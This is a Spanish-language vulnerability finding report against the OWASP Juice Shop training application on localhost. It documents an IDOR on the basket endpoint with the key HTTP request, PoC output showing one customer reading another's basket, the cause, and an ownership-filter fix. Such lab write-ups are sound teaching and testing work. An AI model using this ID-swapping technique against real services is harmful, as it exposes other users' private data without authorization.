---
type: finding
target: juice-shop
slug: 04-idor-basket
class: idor
owasp: A01:2021 Broken Access Control
challenge: View Basket
severity: Medium
status: valid
created: 2026-12-22
---

# IDOR: lectura de la cesta de otro usuario

## Resumen
El servidor exige sesión, pero busca la cesta solo por `id` y no comprueba que pertenezca a quien la pide.

## Ubicación
- **Endpoint:** `GET /rest/basket/:id`
- **Parámetro / campo:** id
- **Precondición:** cualquier cuenta de cliente

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/04-idor-basket.sh
```

Petición clave:
```http
GET /rest/basket/<cesta de B> HTTP/1.1
Host: localhost:3000
Authorization: Bearer <token de A>
```

**Payload:**
```text
<id de la cesta de B>
```

## Evidencia
Salida real de la PoC (`evidencia/04-idor-basket.txt`):
```text
CONTROL sin token, cesta de B -> 401
NORMAL  A lee su cesta  -> {"cesta":6,"UserId":26}
ATAQUE  A lee la de B   -> {"cesta":7,"UserId":27,"productos":["Apple Juice (1000ml)"]}
RETO View Basket: RESUELTO
```
- **Caido:** petición 464, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-04"`.

## Impacto
Un cliente puede leer cestas ajenas. Los identificadores son consecutivos, así que son fáciles de adivinar.

## Qué no funciona
- Sin token devuelve 401: hay autenticación, falta autorización.

## Por qué funciona
Autenticación es saber quién eres; autorización, qué puedes ver. Aquí solo existe la primera. Por eso se prueban siempre dos cuentas.

## Remediación
Filtrar por propietario: `where: { id, UserId: <usuario de la sesión> }`.

## Validación
VERDICT: VALID
SEVERITY: Medium
CONFIDENCE: high
REASONING: Reproducido por el revisor con peticiones propias y control negativo.
